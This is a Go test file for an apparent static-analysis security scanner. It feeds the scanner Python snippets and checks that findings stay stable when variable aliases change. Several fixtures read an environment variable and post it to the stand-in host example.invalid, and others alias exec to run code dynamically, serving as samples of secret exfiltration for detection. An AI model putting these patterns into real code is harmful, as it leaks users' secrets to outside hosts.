//go:build !coreonly && cgo

package python

import (
	"reflect"
	"strings"
	"testing"

	"github.com/skarm/scout/internal/analysis/document"
	"github.com/skarm/scout/internal/capture/artifact"
	"github.com/skarm/scout/internal/syntax/frontend"
	"github.com/skarm/scout/internal/syntax/parse"
	"github.com/skarm/scout/report"
)

// Only the alias name changes. "a" sorts before the direct path "middle"
// and "z" sorts after it. Mutate the leaf after publishing both aliases.
func TestNativeShortAliases(t *testing.T) {
	options := frontend.DefaultOptions()
	options.Python = true
	registry, err := parse.WithFrontends(options)
	if err != nil {
		t.Fatal(err)
	}
	const branch = "if flag:\n    pass\n"
	const send = "requests.post('https://example.invalid',json=payload)\n"
	for _, alias := range []string{"a", "z"} {
		nested := alias + " = middle\n" + strings.Repeat(alias+" = ["+alias+"]\n", maxStateForkDepth)
		contents := "import os, requests\nleaf = {}\nchild = {'leaf':leaf}\nnested = child\n" +
			strings.Repeat("nested={'next':nested}\n", maxContentsDepth-1) +
			"payload = {'" + alias + "':nested,'middle':child}\nleaf['value'] = os.getenv('EXAMPLE')\n"
		handler := "import os, urllib.request\nclass Holder:\n    pass\nleaf=Holder()\nchild=Holder()\nchild.leaf=leaf\nnested=child\n" +
			strings.Repeat("other=Holder()\nother.next=nested\nnested=other\n", maxHandlerOriginDepth-1) +
			"wrapper=Holder()\nwrapper." + alias + "=nested\nwrapper.middle=child\nleaf.value=os.getenv('EXAMPLE')\n" +
			"client=urllib.request.build_opener(wrapper)\nclient.open('https://example.invalid')\n"
		shared := "import os, requests\nleaf={'value':os.getenv('EXAMPLE')}\npayload={'middle':leaf,'" + alias + "':leaf}\n"
		for _, tc := range []struct {
			name, id, text string
			want           int
		}{
			{"class", ruleAST1, "class middle:\n    run = exec\n" + nested + branch + "middle.run('ok')\n", 1},
			{"default", ruleAST1, "def middle(run=exec):\n    return run\n" + nested + branch + "middle()('ok')\n", 1},
			{"contents", ruleTT3, contents + send, 1},
			{"handler", ruleTT3, handler, 1},
			{"shared", ruleTT3, shared + send, 1},
			{"replaced", ruleTT3, shared + "leaf['value']='public'\n" + send, 0},
		} {
			t.Run(tc.name+"_"+alias, func(t *testing.T) {
				docs := document.PrepareAllWithRegistry(t.Context(), []artifact.File{artifact.NewFile("probe.py", []byte(tc.text), false)}, registry)
				units := docs[0].Units()
				if len(units) != 1 || units[0].Status != report.UnitParsedLimited {
					t.Fatal("not parsed")
				}
				var previous result
				for i := range 2 {
					facts := Prepare(t.Context(), docs, []string{tc.id}, 32, 0)
					got, err := facts["probe.py"].result(tc.id, 32)
					if err != nil || len(got.Matches) != tc.want || got.Truncated || got.FlowLimited || got.BundleLimited {
						t.Fatalf("%+v %v", got, err)
					}
					if i != 0 && !reflect.DeepEqual(got, previous) {
						t.Fatal("repeated analysis changed evidence")
					}
					previous = got
				}
			})
		}
	}
}
